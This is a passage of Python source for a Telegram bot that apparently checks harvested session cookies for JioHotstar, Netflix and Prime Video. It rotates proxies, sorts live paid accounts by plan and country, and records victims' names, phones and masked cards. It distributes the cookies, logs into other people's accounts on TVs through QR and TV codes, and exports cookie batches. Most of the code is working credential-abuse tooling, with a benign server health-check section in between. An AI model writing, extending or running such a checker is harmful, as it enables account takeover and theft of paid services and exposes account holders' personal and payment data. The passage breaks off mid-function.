        "x-hs-platform": "web", "x-hs-app": "260306000",
        "cookie": cookie_str,
        "user-agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
        "x-country-code": "in", "referer": "https://www.hotstar.com/in/home",
    }
    if session_token: headers["x-hs-usertoken"] = session_token
    if device_id: headers["x-hs-device-id"] = device_id
    last_err = None
    for attempt in range(JHS_CHECK_RETRIES):
        proxy = _jhs_get_next_proxy()
        try:
            r = _do_http("GET", JHS_SETTINGS_URL, headers=headers, timeout=timeout,
                         allow_redirects=True, proxy=proxy)
            if r.status_code != 200:
                last_err = f"HTTP {r.status_code}"; STATS["jhs_proxy_rotations"] += 1; continue
            text = r.text
            if "ERR_UM_USER_LOGGED_OUT" in text:
                return {"status": "DEVICE_LIMIT", "name": name, "phone": phone,
                        "plan": jwt_plan, "expiry": jwt_expiry, "is_subscribed": False}
            if "Plan expires in" in text or "Plan expires on" in text:
                days_match = re.search(r"Plan expires in (\d+) days", text) or \
                             re.search(r"expires in (\d+) days", text)
                days_left = days_match.group(1) if days_match else "?"
                plan = jwt_plan
                if "JioFiber Plan" in text: plan = "JioFiber Plan"
                elif "JHSMobileLite" in text: plan = "JHSMobileLite"
                elif "HotstarSuper" in text: plan = "HotstarSuper"
                elif "HotstarBundle" in text: plan = "HotstarBundle"
                elif "SingleDevice" in text: plan = "SingleDevice"
                show_ads = "No" if '"showAds":"0"' in text else "Yes"
                return {"status": "LIVE", "name": name, "phone": phone, "plan": plan,
                        "expiry": jwt_expiry, "days_left": days_left, "show_ads": show_ads,
                        "is_subscribed": True}
            return {"status": "FREE", "name": name, "phone": phone, "plan": jwt_plan,
                    "expiry": jwt_expiry, "is_subscribed": False}
        except Exception as e:
            last_err = str(e)[:60]; STATS["jhs_proxy_rotations"] += 1; continue
    return None

def _check_jhs_one(path: Path) -> dict:
    try: raw = path.read_text(encoding="utf-8", errors="ignore")
    except Exception as e: return {"file": path.name, "kind": "jhs", "status": "ERR", "error": str(e)[:80]}
    ck = jhs_extract_dict(raw)
    if not ck: return {"file": path.name, "kind": "jhs", "status": "DEAD", "error": "no sessionUserUP/userUP"}
    info = jhs_check_account(ck)
    if not info: return {"file": path.name, "kind": "jhs", "status": "DEAD", "error": "all proxies failed"}
    status = info.get("status")
    if status == "LIVE":
        return {"file": path.name, "kind": "jhs", "status": "HIT",
                "user": info.get("name", "unknown"), "country": "IN",
                "plan": info.get("plan", "?"), "expiry": info.get("expiry"),
                "days_left": info.get("days_left"), "show_ads": info.get("show_ads"),
                "phone": info.get("phone"), "raw": raw, "error": None, "paid": True}
    if status == "DEVICE_LIMIT":
        return {"file": path.name, "kind": "jhs", "status": "ONHOLD",
                "user": info.get("name", "unknown"), "country": "IN",
                "plan": info.get("plan", "?"), "raw": raw, "error": "device_limit",
                "paid": True, "on_hold": True}
    if status == "FREE":
        return {"file": path.name, "kind": "jhs", "status": "FREE",
                "user": info.get("name", "unknown"), "country": "IN", "plan": "Free",
                "raw": raw, "error": None, "paid": False}
    return {"file": path.name, "kind": "jhs", "status": "DEAD", "error": "unknown"}

def jhs_list_staging_files():
    if not JHS_DIR.exists(): return []
    try: return [f for f in JHS_DIR.iterdir() if f.is_file() and f.suffix.lower() in (".txt", ".json")]
    except Exception: return []

def _jhs_load_usage() -> dict:
    try: return json.loads(JHS_COOKIE_USAGE_FILE.read_text(encoding="utf-8"))
    except Exception: return {}

def _jhs_save_usage(usage: dict):
    try: JHS_COOKIE_USAGE_FILE.write_text(json.dumps(usage), encoding="utf-8")
    except Exception as e: log.warning(f"jhs usage save: {e}")

def _jhs_get_usage(fname: str) -> int: return _jhs_load_usage().get(fname, 0)
def _jhs_increment_usage(fname: str) -> int:
    usage = _jhs_load_usage(); usage[fname] = usage.get(fname, 0) + 1
    _jhs_save_usage(usage); return usage[fname]
def _jhs_clear_usage(fname: str):
    usage = _jhs_load_usage(); usage.pop(fname, None); _jhs_save_usage(usage)

def jhs_pick_available_cookie():
    files = _hits_files("jhs")
    if not files: return None, "no JHS cookies in hits/jhs", None
    available = [f for f in files if _jhs_get_usage(f.name) < JHS_COOKIE_USAGE_LIMIT]
    if not available: return None, f"all JHS cookies used {JHS_COOKIE_USAGE_LIMIT}/{JHS_COOKIE_USAGE_LIMIT}", None
    random.shuffle(available)
    path = available[0]
    try: raw = path.read_text(encoding="utf-8", errors="ignore")
    except Exception as e: return None, f"read failed: {e}", None
    ck = jhs_extract_dict(raw)
    if not ck: return None, "cookie parse failed", None
    name = path.stem.split("_")[0] if "_" in path.stem else path.stem
    return path, ck, name

def jhs_activate_qr(qr_url: str, ck: dict):
    cookie_str = "; ".join(f"{k}={v}" for k, v in ck.items())
    token = ck.get("sessionUserUP") or ck.get("userUP")
    if token: cookie_str += f"; userUP={token}"
    headers = {
        "authority": "www.hotstar.com",
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "accept-language": "en-MM,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
        "cookie": cookie_str,
        "sec-ch-ua": '"Chromium";v="137", "Not/A)Brand";v="24"',
        "sec-ch-ua-mobile": "?1", "sec-ch-ua-platform": '"Android"',
        "sec-fetch-dest": "document", "sec-fetch-mode": "navigate",
        "sec-fetch-site": "none", "upgrade-insecure-requests": "1",
        "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36",
    }
    last_err = None
    for attempt in range(JHS_ACTIVATE_RETRIES):
        proxy = _jhs_get_next_proxy()
        proxies = {"http": proxy, "https": proxy} if proxy else None
        if HAS_CLOUDSCRAPER:
            try:
                scraper = cloudscraper.create_scraper()
                response = scraper.get(qr_url, headers=headers, timeout=30, proxies=proxies)
                if response.status_code == 200:
                    t = response.text.lower()
                    if "success" in t or "activated" in t: return True, "Activation Successful"
                    if "jiohotstar" in response.text and "watch tv shows" in t: return True, "Page loaded! TV activation in progress"
                    return True, "Request completed. Check your TV"
                last_err = f"HTTP {response.status_code}"; STATS["jhs_proxy_rotations"] += 1; continue
            except Exception as e:
                last_err = str(e)[:60]; STATS["jhs_proxy_rotations"] += 1; continue
        try:
            r = _do_http("GET", qr_url, headers=headers, timeout=30, allow_redirects=True, proxy=proxy)
            if r.status_code == 200:
                t = r.text.lower()
                if "success" in t or "activated" in t: return True, "Activation Successful"
                if "jiohotstar" in r.text and "watch tv shows" in t: return True, "Page loaded! TV activation in progress"
                return True, "Request completed. Check your TV"
            last_err = f"HTTP {r.status_code}"; STATS["jhs_proxy_rotations"] += 1; continue
        except Exception as e:
            last_err = str(e)[:60]; STATS["jhs_proxy_rotations"] += 1; continue
    return False, f"All {JHS_ACTIVATE_RETRIES} proxies failed ({last_err})"


# ===========================================================================
# Per-cookie analysis
# ===========================================================================
def _check_amzn_one(path: Path) -> dict:
    try:
        jar, raw = load_cookie_file(str(path))
    except Exception as e:
        return {"file": path.name, "kind": "amzn", "status": "ERR", "error": str(e)[:80]}
    if not has_session(jar):
        return {"file": path.name, "kind": "amzn", "status": "DEAD", "error": "no session"}
    chk = validate_session(jar)
    if not chk.get("valid"):
        return {"file": path.name, "kind": "amzn", "status": "DEAD", "error": chk.get("error", "invalid")[:80]}
    det = fetch_subscription_details(jar)
    paid = bool(det.get("is_subscribed"))
    return {"file": path.name, "kind": "amzn", "status": "HIT" if paid else "FREE",
            "user": det.get("account_name") or "unknown", "country": det.get("country", "XX"),
            "plan": det.get("plan", "Prime Video"), "payment": det.get("payment_method"),
            "profiles": det.get("profiles"), "paid": paid, "raw": raw, "error": None}

def _check_nflx_one(path: Path) -> dict:
    try: raw = path.read_text(encoding="utf-8", errors="ignore")
    except Exception as e: return {"file": path.name, "kind": "nflx", "status": "ERR", "error": str(e)[:80]}
    ck = nf_extract_dict(raw)
    if not ck: return {"file": path.name, "kind": "nflx", "status": "DEAD", "error": "no NetflixId"}
    info = nf_check_account(ck)
    if not info: return {"file": path.name, "kind": "nflx", "status": "DEAD", "error": "login dead"}
    paid = bool(info.get("is_subscribed")) or bool(info.get("has_token"))
    on_hold = bool(info.get("is_on_hold"))
    user = info.get("email") or info.get("name") or path.stem[:28] or "unknown"
    status = "HIT" if (paid and not on_hold) else ("ONHOLD" if on_hold else "FREE")
    return {"file": path.name, "kind": "nflx", "status": status, "user": user,
            "country": info.get("country", "XX"),
            "plan": info.get("plan") or ("paid" if info.get("has_token") else "no-plan"),
            "plan_key": info.get("plan_key"), "payment": info.get("payment_method"),
            "masked_card": info.get("masked_card"), "profiles": info.get("profiles"),
            "member_since": info.get("member_since"), "next_billing": info.get("next_billing"),
            "video_quality": info.get("video_quality"), "max_streams": info.get("max_streams"),
            "plan_price": info.get("plan_price"), "hold_status": info.get("hold_status"),
            "paid": paid, "on_hold": on_hold, "raw": raw, "error": None}

def _check_one(path: Path, kind: str) -> dict:
    try:
        if kind == "amzn": return _check_amzn_one(path)
        if kind == "nflx": return _check_nflx_one(path)
        if kind == "jhs":  return _check_jhs_one(path)
    except Exception as e: return {"file": path.name, "kind": kind, "status": "ERR", "error": str(e)[:80]}
    return {"file": path.name, "kind": kind, "status": "ERR", "error": f"unknown kind {kind}"}


# ===========================================================================
# hits/_meta.json
# ===========================================================================
def _hit_meta_from_check(r: dict, fname: str | None = None) -> dict:
    item = {"file": fname or r.get("file", "?"), "user": r.get("user") or "unknown",
            "country": (r.get("country") or "??").upper(), "plan": r.get("plan") or "?",
            "payment": r.get("payment"), "profiles": r.get("profiles"),
            "paid": bool(r.get("paid")), "ts": time.time()}
    for k in ("masked_card","member_since","next_billing","video_quality","max_streams",
             "plan_price","hold_status","expiry","days_left","show_ads","phone","plan_key"):
        if r.get(k): item[k] = r[k]
    if r.get("on_hold") is not None: item["on_hold"] = bool(r["on_hold"])
    return item

def _load_meta():
    global _META
    with _META_LOCK:
        try:
            data = json.loads(HITS_META.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                _META = {"amzn": list(data.get("amzn", [])), "nflx": list(data.get("nflx", [])),
                         "jhs": list(data.get("jhs", []))}
                log.info(f"meta loaded: {len(_META['amzn'])} amzn, {len(_META['nflx'])} nflx, {len(_META['jhs'])} jhs")
                return
        except (OSError, json.JSONDecodeError): pass
        _META = {"amzn": [], "nflx": [], "jhs": []}
    if HITS_AMZN.exists() or HITS_NFLX.exists() or HITS_JHS.exists():
        _rebuild_meta_from_disk()

def _save_meta_locked():
    try:
        HITS_DIR.mkdir(parents=True, exist_ok=True)
        tmp = HITS_META.with_suffix(".tmp")
        tmp.write_text(json.dumps(_META, ensure_ascii=False, indent=2), encoding="utf-8")
        tmp.replace(HITS_META)
    except OSError as e: log.warning(f"meta save: {e}")

def _meta_append(service: str, item: dict):
    with _META_LOCK:
        _META[service] = [x for x in _META[service] if x.get("file") != item.get("file")]
        _META[service].append(item); _save_meta_locked()

def _meta_remove(service: str, fname: str):
    with _META_LOCK:
        _META[service] = [x for x in _META[service] if x.get("file") != fname]
        _save_meta_locked()

def _meta_get(service: str) -> list:
    with _META_LOCK: return list(_META.get(service, []))

def _meta_get_by_plan(plan_key: str) -> list:
    with _META_LOCK: return [x for x in _META.get("nflx", []) if x.get("plan_key") == plan_key]

def _rebuild_meta_from_disk():
    log.warning("meta missing — rebuilding from hit folders (slow)")
    for svc in ("amzn", "nflx", "jhs"):
        files = _hits_files(svc)
        if not files: continue
        with ThreadPoolExecutor(max_workers=CHECK_WORKERS) as pool:
            futs = {pool.submit(_check_one, f, svc): f for f in files}
            for fut in as_completed(futs):
                try: r = fut.result()
                except Exception: continue
                if r.get("status") == "HIT": _meta_append(svc, _hit_meta_from_check(r))


# ===========================================================================
# Promote loop — v8.1: AMZN -> Prime Cookies Hit/, NFLX -> Netflix Cookies Hit/<plan>/, JHS -> hits/jhs/
# ===========================================================================
def _promote_one(path: Path, service: str) -> str:
    try: result = _check_one(path, service)
    except Exception as e:
        log.warning(f"promote check {path.name}: {e}")
        try: path.unlink()
        except OSError: pass
        return "dropped"
    status = result.get("status")
    if status == "HIT":
        if service == "nflx":
            plan_key = result.get("plan_key") or "unknown"
            # v8.1: Free plan is removed from vault — drop free accounts instead of promoting
            if plan_key == "free":
                try: path.unlink(); log.info(f"DROP free nflx {path.name} (Free plan not promoted)")
                except OSError: pass
                return "dropped"
            plan_dir = NFLX_PLAN_DIRS.get(plan_key, NFLX_PLAN_DIRS["unknown"])
            plan_dir.mkdir(parents=True, exist_ok=True)
            dest = _unique_path(plan_dir, path.stem, path.suffix or ".txt")
            try: shutil.copy2(path, dest)
            except OSError as e:
                log.warning(f"promote copy {path.name}: {e}")
                return "skip"
            meta_item = _hit_meta_from_check(result, dest.name)
            _meta_append(service, meta_item)
            log.info(f"PROMOTE {service} {path.name} -> {dest.name} ({meta_item['country']}) [Netscape plan={plan_key}]")
            try: path.unlink()
            except OSError: pass
            return "promoted"
        elif service == "amzn":
            HITS_AMZN.mkdir(parents=True, exist_ok=True)
            # v7.8: convert to clean Netscape (strip Serzex footer)
            clean_raw = _clean_prime_cookie(result.get("raw", ""))
            dest = _unique_path(HITS_AMZN, path.stem, path.suffix or ".txt")
            try: dest.write_text(clean_raw, encoding="utf-8")
            except OSError as e:
                log.warning(f"promote write {path.name}: {e}")
                return "skip"
            meta_item = _hit_meta_from_check(result, dest.name)
            _meta_append(service, meta_item)
            log.info(f"PROMOTE {service} {path.name} -> {dest.name} ({meta_item['country']}) [Netscape]")
            try: path.unlink()
            except OSError: pass
            return "promoted"
        else:  # jhs
            dest_dir = HITS_JHS
            dest_dir.mkdir(parents=True, exist_ok=True)
            dest = _unique_path(dest_dir, path.stem, path.suffix or ".txt")
            try: shutil.copy2(path, dest)
            except OSError as e:
                log.warning(f"promote copy {path.name}: {e}")
                return "skip"
            meta_item = _hit_meta_from_check(result, dest.name)
            _meta_append(service, meta_item)
            log.info(f"PROMOTE {service} {path.name} -> {dest.name} ({meta_item['country']})")
            try: path.unlink()
            except OSError: pass
            return "promoted"
    try: path.unlink(); log.info(f"DROP {service} {path.name} ({status})")
    except OSError: pass
    return "dropped"

def _promote_pass(service: str) -> int:
    with _PROMOTE_STATE_LOCK:
        if _PROMOTE_RUNNING.get(service):
            log.info(f"promote {service}: already running, skipping"); return 0
        _PROMOTE_RUNNING[service] = True
    try:
        if service == "amzn":
            files = sorted(VAULT_DIR.glob("*.txt")) if VAULT_DIR.exists() else []
        elif service == "nflx":
            files = nf_list_staging_files()
        elif service == "jhs":
            files = jhs_list_staging_files()
        else: return 0
        if not files: return 0
        log.info(f"promote {service}: {len(files)} staging file(s) to check")
        promoted = 0
        workers = min(CHECK_WORKERS, max(1, len(files)))
        with ThreadPoolExecutor(max_workers=workers) as pool:
            futs = {pool.submit(_promote_one, f, service): f for f in files}
            for fut in as_completed(futs):
                try:
                    r = fut.result()
                    if r == "promoted": promoted += 1; STATS["promoted"] += 1
                    elif r == "dropped": STATS["dropped"] += 1
                except Exception as e: log.warning(f"promote future: {e}")
        return promoted
    finally:
        with _PROMOTE_STATE_LOCK: _PROMOTE_RUNNING[service] = False

def _promote_loop():
    log.info(f"promote daemon started (interval={PROMOTE_INTERVAL}s)")
    slept = 0
    while slept < 15 and not _shutdown: time.sleep(2); slept += 2
    while not _shutdown:
        try:
            j = _promote_pass("jhs"); a = _promote_pass("amzn"); n = _promote_pass("nflx")
            if a or n or j: log.info(f"promote sweep: +{a} amzn, +{n} nflx, +{j} jhs -> hits/")
        except Exception as e: log.warning(f"promote loop err: {e}")
        tick = 0
        while tick < PROMOTE_INTERVAL and not _shutdown: time.sleep(5); tick += 5
    log.info("promote daemon exited")

def ensure_cache(service: str, force: bool = False) -> list:
    if force: _promote_pass(service)
    return _meta_get(service)

def _cache_age(service: str):
    items = _meta_get(service)
    if not items: return None
    latest = max((x.get("ts", 0) for x in items), default=0)
    if not latest: return "?"
    age = int(time.time() - latest)
    if age < 60: return f"{age}s"
    if age < 3600: return f"{age//60}m"
    return f"{age//3600}h"


# ===========================================================================
# Pending activation states
# ===========================================================================
def _pending_set(chat_id, service, file_hash):
    with _PENDING_LOCK:
        now = time.time()
        for k in list(_PENDING_ACTIVATION.keys()):
            if now - _PENDING_ACTIVATION[k]["ts"] > _PENDING_TTL: del _PENDING_ACTIVATION[k]
        _PENDING_ACTIVATION[chat_id] = {"service": service, "hash": file_hash, "ts": now}

def _pending_get(chat_id):
    with _PENDING_LOCK:
        p = _PENDING_ACTIVATION.get(chat_id)
        if not p: return None
        if time.time() - p["ts"] > _PENDING_TTL: del _PENDING_ACTIVATION[chat_id]; return None
        return dict(p)

def _pending_clear(chat_id):
    with _PENDING_LOCK: _PENDING_ACTIVATION.pop(chat_id, None)

def _find_hit_file(service, file_hash):
    files = _hits_files(service)
    for f in files:
        if _acct_hash(f.name) == file_hash: return f
    return None

def _qr_pending_set(chat_id):
    with _PENDING_QR_LOCK:
        now = time.time()
        for k in list(_PENDING_QR.keys()):
            if now - _PENDING_QR[k] > _PENDING_QR_TTL: del _PENDING_QR[k]
        _PENDING_QR[chat_id] = now

def _qr_pending_get(chat_id):
    with _PENDING_QR_LOCK:
        ts = _PENDING_QR.get(chat_id)
        if not ts: return False
        if time.time() - ts > _PENDING_QR_TTL: del _PENDING_QR[chat_id]; return False
        return True

def _qr_pending_clear(chat_id):
    with _PENDING_QR_LOCK: _PENDING_QR.pop(chat_id, None)


# ===========================================================================
# Health
# ===========================================================================
@dataclass
class Finding:
    severity: str; area: str; field: str; message: str

def _safe_read(p):
    try: return Path(p).read_text(errors="replace")
    except Exception: return None

def check_memory():
    raw = _safe_read("/proc/meminfo")
    if not raw: return [Finding("WARN","memory","procfs","unreadable")]
    kv = dict(re.findall(r"(\w+):\s+(\d+)", raw))
    total = int(kv.get("MemTotal",0)); avail = int(kv.get("MemAvailable", kv.get("MemFree",0)))
    if not total: return [Finding("WARN","memory","meminfo","no totals")]
    used = 100.0*(total-avail)/total
    findings = [Finding("FAIL" if used>95 else "WARN" if used>85 else "OK","memory","ram_used_pct",
                    f"{used:.1f}% (avail {avail//1024}M / {total//1024}M)")]
    swap_total = int(kv.get("SwapTotal",0)); swap_free = int(kv.get("SwapFree",0))
    if swap_total == 0: findings.append(Finding("WARN","memory","swap","no swap configured"))
    else:
        findings.append(Finding("OK","memory","swap_used_pct",f"{100.0*(swap_total-swap_free)/swap_total:.1f}%"))
    return findings

def check_cpu():
    try: l1,l5,l15 = os.getloadavg()
    except Exception: return [Finding("WARN","cpu","loadavg","unavailable")]
    cores = os.cpu_count() or 1; lpc = l1/cores
    return [Finding("FAIL" if lpc>2 else "WARN" if lpc>1 else "OK","cpu","load1_per_core",
                    f"{l1:.2f}/{cores}={lpc:.2f} (5m {l5:.2f}, 15m {l15:.2f})")]

def check_disk():
    out = []
    for m in ("/", "/var", "/home", "/tmp"):
        try:
            if not os.path.ismount(m): continue
            du = shutil.disk_usage(m)
        except Exception: continue
        pct = 100.0*du.used/du.total if du.total else 0
        out.append(Finding("FAIL" if pct>95 else "WARN" if pct>85 else "OK","disk",
                           f"{m.rstrip('/') or '/'}_used_pct",
                           f"{pct:.1f}% ({du.free//(1024**3)}G free / {du.total//(1024**3)}G)"))
    return out

def check_network():
    out = []
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(2); s.connect(("1.1.1.1", 53)); s.close()
        out.append(Finding("OK","network","socket","reachable"))
    except Exception as e: out.append(Finding("FAIL","network","socket",str(e)))
    t0 = time.time()
    try:
        old = socket.getdefaulttimeout(); socket.setdefaulttimeout(2)
        try: socket.gethostbyname("example.com")
        finally: socket.setdefaulttimeout(old)
        out.append(Finding("OK","network","dns",f"{(time.time()-t0)*1000:.0f}ms"))
    except Exception as e: out.append(Finding("FAIL","network","dns",str(e)))
    return out

def run_health():
    out = []
    for fn in (check_network, check_disk, check_memory, check_cpu):
        try: out += fn()
        except Exception as e: out.append(Finding("WARN", fn.__name__, "probe_error", str(e)))
    return out

def format_health(fs):
    order = {"CRIT":0,"FAIL":0,"WARN":1,"OK":2}
    lines = ["=== LIVE HEALTH ==="]
    for f in sorted(fs, key=lambda x: order.get(x.severity,5)):
        lines.append(f"[{f.severity:4}] {f.area:<8} {f.field:<18} {f.message}")
    return "\n".join(lines)


# ===========================================================================
# NF Checker + Prime checker subprocess
# ===========================================================================
def run_nf_checker(input_folder, threads=5):
    if not NF_CHECKER_SCRIPT.exists():
        return {"ok": False, "error": f"{NF_CHECKER_SCRIPT} not found"}
    try:
        stdin_data = f"1\n{input_folder}\n{threads}\n\nn\n"
        proc = subprocess.run([sys.executable, str(NF_CHECKER_SCRIPT)],
            input=stdin_data, capture_output=True, text=True, timeout=900)
        out = proc.stdout or ""
        total = hits = bad = errors = 0
        for label, var in [("total","total"),("hits","hits"),("bad","bad"),("errors","errors")]:
            m = re.search(rf"{'Total Checked' if label=='total' else label.capitalize()}\s*:\s*(\d+)", out)
            if m: exec(f"{var} = int(m.group(1))")
        STATS["nfcheck_runs"] += 1; STATS["nfcheck_hits"] += hits
        return {"ok": proc.returncode == 0, "stdout": out[-3000:], "stderr": proc.stderr[-500:],
                "total": total, "hits": hits, "bad": bad, "errors": errors}
    except Exception as e:
        return {"ok": False, "error": str(e)}

def run_prime_checker(input_folder, thread_count=30):
    if not PRIME_CHECKER_SCRIPT.exists():
        return {"ok": False, "error": f"{PRIME_CHECKER_SCRIPT} not found"}
    try:
        proc = subprocess.run([sys.executable, str(PRIME_CHECKER_SCRIPT)],
            input=f"{input_folder}\n{thread_count}\n", capture_output=True, text=True, timeout=600)
        out = proc.stdout or ""
        total = valid = invalid = 0
        m = re.search(r"Total:\s*(\d+)\s*\|\s*Valid:\s*(\d+)\s*\|\s*Invalid:\s*(\d+)", out)
        if m: total = int(m.group(1)); valid = int(m.group(2)); invalid = int(m.group(3))
        STATS["prime_checks"] += total; STATS["prime_hits"] += valid
        return {"ok": proc.returncode == 0, "stdout": out[-2000:], "stderr": proc.stderr[-500:],
                "total": total, "valid": valid, "invalid": invalid}
    except Exception as e:
        return {"ok": False, "error": str(e)}


# ===========================================================================
# Telegram helpers — v7.8: faster retry, shorter timeouts
# ===========================================================================
def tg(method, timeout=TIMEOUT_ACK, retries=2, **params):
    if not BOT_TOKEN: return {"ok": False, "error": "no token"}
    last_err = None
    for attempt in range(retries):
        try:
            r = _do_http("POST", f"https://api.telegram.org/bot{BOT_TOKEN}/{method}",
                        headers={"Content-Type": "application/json"},
                        data=json.dumps(params).encode(), timeout=timeout)
            if not r.text or not r.text.strip():
                last_err = "empty response"
                if attempt < retries - 1: time.sleep(0.5); continue
                return {"ok": False, "error": "empty response"}
            return r.json()
        except json.JSONDecodeError:
            last_err = "JSON decode error"
            if attempt < retries - 1: time.sleep(0.5); continue
            return {"ok": False, "error": last_err}
        except Exception as e:
            last_err = str(e)
            if attempt < retries - 1: time.sleep(0.5); continue
    return {"ok": False, "error": last_err}

def tg_send(chat_id, text, reply_to=None, reply_markup=None):
    chunks = [text[i:i+4000] for i in range(0, len(text), 4000)] or [""]
    for i, ch in enumerate(chunks):
        p = {"chat_id": chat_id, "text": ch, "disable_web_page_preview": True}
        if reply_to and i == 0: p["reply_to_message_id"] = reply_to
        if reply_markup and i == len(chunks) - 1: p["reply_markup"] = reply_markup
        tg("sendMessage", **p)

def tg_ack(chat_id, text, reply_to=None):
    p = {"chat_id": chat_id, "text": text, "disable_web_page_preview": True}
    if reply_to: p["reply_to_message_id"] = reply_to
    r = tg("sendMessage", timeout=TIMEOUT_ACK, **p)
    return r.get("result", {}).get("message_id")

def tg_edit(chat_id, message_id, text, reply_markup=None):
    if not message_id: tg_send(chat_id, text, reply_markup=reply_markup); return
    chunks = [text[i:i+4000] for i in range(0, len(text), 4000)] or [""]
    p = {"chat_id": chat_id, "message_id": message_id, "text": chunks[0], "disable_web_page_preview": True}
    if reply_markup: p["reply_markup"] = reply_markup
    tg("editMessageText", timeout=TIMEOUT_ACK, **p)
    for ch in chunks[1:]: tg_send(chat_id, ch)

def tg_answer_cb(cb_id, text=None):
    p = {"callback_query_id": cb_id}
    if text: p["text"] = text
    tg("answerCallbackQuery", timeout=TIMEOUT_ACK, **p)

_COMMANDS_FLAG = STATE_DIR / "cmds_v81.set"  # v8.1: force re-set on upgrade from v8.0

def set_commands():
    if _COMMANDS_FLAG.exists(): return
    cmds = [
        {"command": "start",  "description": "Welcome + menu buttons"},
        {"command": "menu",   "description": "Show buttons"},
        {"command": "browse", "description": "Browse hits by country"},
        {"command": "amzn",   "description": "/amzn <6-char> — PrimeVideo"},
        {"command": "tv",     "description": "/tv <8-digit> — Netflix TV"},
        {"command": "jhs",    "description": "/jhs — JioHotstar QR login"},
        {"command": "nftoken", "description": "/nftoken — Netflix mobile login link"},
        {"command": "nfcheck",  "description": "Run nf_checker.py (privileged)"},
        {"command": "nfcookie",   "description": "Export all nflx cookies (privileged)"},
        {"command": "amzncookie", "description": "Export all amzn cookies (privileged)"},
        {"command": "jhscookie",  "description": "Export all jhs cookies (privileged)"},
        {"command": "jhsrefresh", "description": "Force JHS promote sweep (privileged)"},
        {"command": "jhsproxy",   "description": "Refresh JHS proxy pool (privileged)"},
        {"command": "primecheck", "description": "Run prime_checker.py (privileged)"},
        {"command": "check",  "description": "Force promote sweep (privileged)"},
        {"command": "health", "description": "VPS health (privileged)"},
        {"command": "files",  "description": "hits + staging files (privileged)"},
        {"command": "stats",  "description": "Working accounts only (privileged)"},
    ]
    ok = tg("setMyCommands", commands=cmds).get("ok")
    log.info(f"setMyCommands ok={ok}")
    if ok:
        try: _COMMANDS_FLAG.write_text(str(time.time()))
        except Exception: pass

def tg_warmup():
    t0 = time.time()
    r = tg("getMe", timeout=4)
    log.info(f"telegram warmup {(time.time()-t0)*1000:.0f}ms ok={r.get('ok')}")


# ===========================================================================
# Keyboard builders
# ===========================================================================
def kb_main(user_id):
    rows = [[{"text": "🔍 Browse Hits", "callback_data": "br"}]]
    if is_privileged(user_id):
        rows.append([{"text": "📊 Stats", "callback_data": "stats"},
                     {"text": "🩺 Health", "callback_data": "health"}])
        rows.append([{"text": "🎬 Prime Check", "callback_data": "pc"}])
    rows.append([{"text": "❓ Help", "callback_data": "help"}])
    return {"inline_keyboard": rows}

def kb_browse():
    a_n = len(_meta_get("amzn")); n_n = len(_meta_get("nflx")); j_n = len(_meta_get("jhs"))
    return {"inline_keyboard": [
        [{"text": f"📺 PrimeVideo ({a_n})", "callback_data": "b:amzn"}],
        [{"text": f"🎬 Netflix ({n_n})", "callback_data": "b:nflx"}],
        [{"text": f"🔥 JioHotstar ({j_n})", "callback_data": "b:jhs"}],
        [{"text": "🔄 Force promote sweep", "callback_data": "rf"}],
        [{"text": "⬅️ Back", "callback_data": "mn"}],
    ]}

def kb_nf_plans():
    rows = []
    for plan_key, label in NFLX_PLAN_LABELS.items():
        # v8.0: hide 'free' plan from Browse Hits list (paid-only view)
        if plan_key == "free": continue
        count = nf_hits_count_by_plan(plan_key)
        if count > 0: rows.append([{"text": f"📦 {label} ({count})", "callback_data": f"np:{plan_key}"}])
    rows.append([{"text": "⬅️ Back", "callback_data": "br"}])
    return {"inline_keyboard": rows}

def kb_countries(service, countries):
    rows = []; row = []
    for cc, cnt in sorted(countries.items(), key=lambda kv: (-kv[1], kv[0])):
        row.append({"text": f"{cc} ({cnt})", "callback_data": f"c:{service}:{cc}"})
        if len(row) == 3: rows.append(row); row = []
    if row: rows.append(row)
    rows.append([{"text": "⬅️ Back", "callback_data": "br"}])
    return {"inline_keyboard": rows}

def kb_accounts_paged(service, country, accounts, page=0):
    per_page = ACCOUNTS_PER_PAGE
    total = len(accounts)
    total_pages = (total + per_page - 1) // per_page
    start = page * per_page; end = start + per_page
    page_accounts = accounts[start:end]
    rows = []
    for it in page_accounts:
        h = _acct_hash(it["file"])
        user = (it.get("user") or "unknown")[:22]; plan = (it.get("plan") or "?")[:18]
        rows.append([{"text": f"👤 {user} — {plan}", "callback_data": f"a:{service}:{h}"}])
    nav_row = []
    if page > 0: nav_row.append({"text": f"⬅️ Prev ({page})", "callback_data": f"pg:{service}:{country}:{page-1}"})
    nav_row.append({"text": f"📄 {page+1}/{total_pages}", "callback_data": "noop"})
    if end < total: nav_row.append({"text": f"Next ➡️ ({page+2})", "callback_data": f"pg:{service}:{country}:{page+1}"})
    if nav_row: rows.append(nav_row)
    rows.append([{"text": "⬅️ Back", "callback_data": f"c:{service}:{country}"}])
    return {"inline_keyboard": rows}

def kb_accounts_paged_plan(plan_key, accounts, page=0):
    per_page = ACCOUNTS_PER_PAGE
    total = len(accounts)
    total_pages = (total + per_page - 1) // per_page
    start = page * per_page; end = start + per_page
    page_accounts = accounts[start:end]
    rows = []
    for it in page_accounts:
        h = _acct_hash(it["file"])
        user = (it.get("user") or "unknown")[:22]; cc = (it.get("country") or "??")[:6]
        rows.append([{"text": f"👤 {user} — {cc}", "callback_data": f"a:nflx:{h}"}])
    nav_row = []
    if page > 0: nav_row.append({"text": f"⬅️ Prev ({page})", "callback_data": f"npp:{plan_key}:{page-1}"})
    nav_row.append({"text": f"📄 {page+1}/{total_pages}", "callback_data": "noop"})
    if end < total: nav_row.append({"text": f"Next ➡️ ({page+2})", "callback_data": f"npp:{plan_key}:{page+1}"})
    if nav_row: rows.append(nav_row)
    rows.append([{"text": "⬅️ Back to plans", "callback_data": "b:nflx"}])
    return {"inline_keyboard": rows}

def kb_account_detail(service, country, file_hash, user_id):
    rows = [[{"text": "📄 Get Cookie (output.txt)", "callback_data": f"gc:{service}:{file_hash}"}]]
    if service != "jhs":
        rows.append([{"text": "🔗 Activate on TV", "callback_data": f"act:{service}:{file_hash}"}])
    # v8.1: NFToken button on Netflix account detail page (/nf from selection)
    if service == "nflx":
